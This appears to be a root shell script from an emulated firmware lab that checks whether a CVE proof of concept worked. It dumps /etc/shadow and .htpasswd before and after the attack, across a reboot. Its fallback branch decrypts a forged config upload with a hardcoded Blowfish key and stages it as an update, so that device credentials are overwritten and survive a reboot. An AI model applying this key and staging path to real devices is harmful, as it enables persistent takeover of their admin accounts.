#!/lab/busybox sh
# Runs as root next to the stock firmware (started by init-lab), prints guest state to the serial console.
# Boot 1: state before / after the attacker's requests, then the boot-time apply step, then a reboot.
# Boot 2: state after the reboot (only if the RAM "flash" survived the QEMU reset).
B=/lab/busybox
export PATH=/sbin:/bin:/usr/sbin:/usr/bin
$B sleep 18
if [ -e /etc_flash/PWNED_BY_CVE_POC ]; then
    echo "=== GUEST SECOND BOOT ==="
    $B cat /proc/uptime
    $B echo "--- /var/web/.htpasswd";          $B cat /var/web/.htpasswd
    $B echo "--- /etc/htpasswd_changed";       $B cat /etc/htpasswd_changed
    $B echo "--- /etc/shadow";                 $B cat /etc/shadow
    $B echo "--- /etc_flash/PWNED_BY_CVE_POC"; $B cat /etc_flash/PWNED_BY_CVE_POC
    echo "=== GUEST SECOND BOOT END ==="
    $B sleep 25
    $B poweroff -f
    exit 0
fi
echo "=== GUEST BEFORE ==="
$B cat /proc/uptime
$B echo "--- /etc_flash/shadow";            $B cat /etc_flash/shadow
$B echo "--- /var/web/.htpasswd";           $B cat /var/web/.htpasswd
$B echo "--- /etc_flash/htpasswd_changed";  $B ls -la /etc_flash/htpasswd_changed
$B echo "--- /etc_flash/PWNED_BY_CVE_POC";  $B ls -la /etc_flash/PWNED_BY_CVE_POC
echo "=== GUEST BEFORE END ==="
i=0
while [ $i -lt 80 ]; do
    [ -e /etc_flash/PWNED_BY_CVE_POC ] && break
    if [ $i -eq 20 ] && [ ! -e /tmp/update/image ] && [ -f /lab/config.bin ]; then
        # Fallback only: cgi_c_update's 'c' branch (libmoros.so 0xb9068/0xb9088/0xb9094) replayed by hand.
        echo "=== GUEST STAGED (cgi_c_update 'c' branch replayed by hand on the forged upload) ==="
        $B mkdir -p /tmp/update
        /cramfs/openssl bf -in /lab/config.bin -out /tmp/z -d -k mu25c89wfvequ19n
        $B mv /tmp/z /tmp/update/image
        /usr/bin/md5sum /tmp/update/image > /tmp/update/image.md5
        $B ls -la /tmp/update
        echo "=== GUEST STAGED ==="
    fi
    $B sleep 1
    i=$((i+1))
done
$B sleep 5
echo "=== GUEST AFTER ==="
$B cat /proc/uptime
$B echo "--- /etc_flash/PWNED_BY_CVE_POC";  $B cat /etc_flash/PWNED_BY_CVE_POC
$B echo "--- /etc_flash/shadow";            $B cat /etc_flash/shadow
$B echo "--- /etc_flash/htpasswd_changed";  $B cat /etc_flash/htpasswd_changed
$B echo "--- /etc_flash/config_magic";      $B cat /etc_flash/config_magic
$B echo "--- /tmp/update";                  $B ls -la /tmp/update
$B echo "--- /tmp/update/image.md5";        $B cat /tmp/update/image.md5
echo "=== GUEST AFTER END ==="
$B sleep 3
echo "=== GUEST APPLY (startup_moros lines 62 and 65-66: cp -a /etc_flash/* /etc/ ; htpasswd_changed -> /var/web/.htpasswd) ==="
$B cp -a /etc_flash/* /etc/
if [ -e /etc/htpasswd_changed ]; then $B cp /etc/htpasswd_changed /var/web/.htpasswd; fi
$B echo "--- /etc/shadow";                 $B cat /etc/shadow
$B echo "--- /var/web/.htpasswd";          $B cat /var/web/.htpasswd
echo "=== GUEST APPLY END ==="
$B sleep 14
echo "=== GUEST REBOOT ==="
$B sync
$B umount /etc_flash
$B sync
$B sleep 2
$B reboot -f
